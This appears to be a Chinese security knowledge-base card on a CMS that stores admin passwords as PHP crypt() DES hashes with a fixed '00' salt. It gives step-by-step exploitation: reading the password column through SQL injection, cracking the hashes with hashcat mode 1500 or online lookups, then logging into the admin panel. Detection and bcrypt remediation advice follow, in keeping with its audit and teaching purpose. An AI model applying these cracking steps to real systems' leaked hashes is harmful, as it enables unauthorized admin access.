---
id: web-generic-auth-php-crypt-salt-00-des-hash-crack
title: PHP crypt() 固定 salt 00 生成 13 位 DES crypt 口令哈希：库中 00 开头的 ps 值用在线哈希站或 hashcat -m 1500 还原（0044EOfKxmlX2 → 123456）
type: scenario
domain: web
path: web/generic/auth
technique: php-crypt-fixed-salt-00-des-crypt-crack
tags:
- php
- cms
- password-hash
- descrypt
- crypt
- hashcat
- code-audit
cve: []
severity: medium
confidence: high
affected_versions: v20180307（原文审计对象版本；未给出修复版本与影响区间）
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1470
  verified_at: '2026-12-21T13:21:30+08:00'
  notes: 已对照原文及 img19/20/21 核对：crypt($abc2,$salt) 固定 salt 00、crypt(123456,00) 得 0044EOfKxmlX2、在线查询得 123456 及库中其它 00 开头 13 位 ps 值均与原文一致；hashcat -m 1500 属补充通用用法且卡内已注明；affected_versions=v20180307 来自原文明确审计版本，原文未给修复区间。
url: /docs/web/generic/auth/web-generic-auth-php-crypt-salt-00-des-hash-crack/
draft: false
kb_aliases:
- PHP crypt DES 哈希破解
- crypt salt 00
- 00 开头 13 位密码哈希
- descrypt 后台密码
- hashcat 1500 PHP crypt
- 0044EOfKxmlX2 → 123456
---

## 一句话结论

某建站 CMS 在修改/添加管理员时用 PHP 内置 `crypt($password, $salt)` 生成口令哈希，`$salt` 是写死的预定义变量 `00`，得到的是传统 DES crypt 哈希（2 字符 salt、共 13 位、全部以 `00` 开头，如 `crypt('123456','00') === '0044EOfKxmlX2'`）。这类哈希只取口令前 8 个字符、算法快且全站同盐，可直接用在线 MD5/哈希查询站或 `hashcat -m 1500` 字典/掩码还原明文（原文在线查到 `0044EOfKxmlX2` → `123456`），配合邮箱即可登录后台。

## 原理

- **生成代码**（修改管理员处）：
  ```php
  if($abc2<>'') { $pscrypt = crypt($abc2, $salt); $wherereps = ",ps= '$pscrypt'"; }
  ```
  `$salt` 为预定义变量、值为 `00`；入库的 `ps` 字段即该返回值。
- **crypt 的 DES 模式**：PHP `crypt()` 在 salt 为 2 个字符且不以 `$` 开头时使用标准 Unix DES crypt（descrypt）：2 字符 salt（字符集 `[./0-9A-Za-z]`）+ 11 字符密文 = 13 位；salt 固定 `00`，所以全表哈希都以 `00` 开头。
- **为什么弱**：
  - 全站固定 salt：相同口令 → 相同哈希，一张按 salt `00` 预计算的彩虹表/在线哈希站的 DES crypt 条目即可反查；
  - DES crypt 只使用口令前 8 个字符、25 轮 DES 迭代，GPU 上可达每秒数百 MH 量级，弱口令秒破；
  - 库中其它账号的 `ps` 同样是 `00` 开头的 13 位串（如 `009U.E4NtCw3g`、`00hzYw5m.HyAY`、`00xAQUKoH1PgE`），可批量处理。
- **原文验证**：对 `123456` 执行 `crypt('123456', '00')` 得 `0044EOfKxmlX2`，与库中某用户的 `ps` 一致；在在线哈希站查询 `0044EOfKxmlX2` 得到 `123456`。
- **与 MD5 的区别**：不是 32 位十六进制 md5；「13 位 + 字符集 `[./0-9A-Za-z]` + 以 `00` 开头」三个特征即可判定为固定 salt `00` 的 descrypt。

## 触发条件

- 已通过 SQL 注入、备份泄露或任意文件读等取得用户表的 `ps` 字段（原文经 Cookie 注入时间盲注取 `email`，同理可读 `ps`）。
- 目标 CMS 用 PHP `crypt()` 且 salt 固定为 `00`（原文审计对象 v20180307 的修改管理员分支）。
- 具备离线破解资源（hashcat/john）或可访问在线哈希查询站。

## 利用步骤

1. 取得 `ps` 字段：`select email, ps from zzz_user`（或经时间盲注逐位读出）。
2. 观察特征：13 位、以 `00` 开头、字符集 `[./0-9A-Za-z]` → descrypt，salt 为 `00`。
3. 本地复核算法：`php -r "echo crypt('123456','00');"` → `0044EOfKxmlX2`。
4. 破解：
   - 在线哈希站直接查 `0044EOfKxmlX2` → `123456`（原文做法）；
   - `hashcat -m 1500 hash.txt wordlist.txt`（descrypt）或 `john hash.txt`；
   - 掩码：`hashcat -m 1500 -a 3 hash.txt ?a?a?a?a?a?a`（按口令长度调整）；
   - salt 固定，可把全表哈希一起跑，一次字典打完。
5. 用对应 `email` + 明文口令登录后台。

## PoC

```bash
# 1) 本地确认算法与 salt（与原文一致的例子）
php -r "echo crypt('123456', '00'), PHP_EOL;"   # 0044EOfKxmlX2

# 2) hashcat 破解 descrypt（mode 1500）
echo '0044EOfKxmlX2' > h.txt
hashcat -m 1500 h.txt /usr/share/wordlists/rockyou.txt --show

# 3) 其它行同法批量：009U.E4NtCw3g / 00hzYw5m.HyAY / 00xAQUKoH1PgE ...
```

说明：原文演示的是把 `crypt('123456','00')` 的结果拿到在线哈希站查询得 `123456`；`hashcat -m 1500`/掩码属按 descrypt 通用用法的补充，原文未演示。

## 变体与关联

- 关联 `[[code-analysis-reverse-firmware-rootfs-shadow-descrypt-john-crack]]`：固件 `/etc/shadow` 的 DES crypt 哈希用 john + 字典还原。
- 关联 `[[iot-hisilicon-dvr-telnet-hardcoded-root-des-hash-xc3511]]`：硬编码 root 的 DES 哈希用 hashcat -m 1500 掩码破出。
- 关联 `[[web-generic-auth-ampache-reset-generated-password-mask-crack]]`：无盐 SHA-256 口令哈希用 hashcat 掩码秒级还原。
- 关联 `[[web-php-weengine-backup-authkey-password-crack]]`：md5(口令+salt+authkey) 的后台口令离线还原。
- 变体：salt 形如 `$1$`/`$5$`/`$6$` 时是 md5-crypt/SHA-256-crypt/SHA-512-crypt（hashcat 500/7400/1800）；只有 2 字符 salt 才是 descrypt。
- 变体：若每用户随机 2 字符 salt，仍可逐用户爆破但无法共享预计算表。
- 边界：口令为强口令、超出字典/掩码空间时不易破；升级为 `password_hash()`（bcrypt/argon2）后失效。

## 检测与防御

- 检测：数据库 `ps` 字段为 13 位且前两位是可打印字符（可用正则 `^[./0-9A-Za-z]{13}$` 粗筛，`00` 开头的即固定 salt 00）；代码审计搜索 `crypt(` 且第二参数为常量。
- 防御：改用 `password_hash($pwd, PASSWORD_BCRYPT)` + `password_verify`，每用户随机盐；禁用弱口令并加登录失败锁定；哈希泄露后立即重置口令。
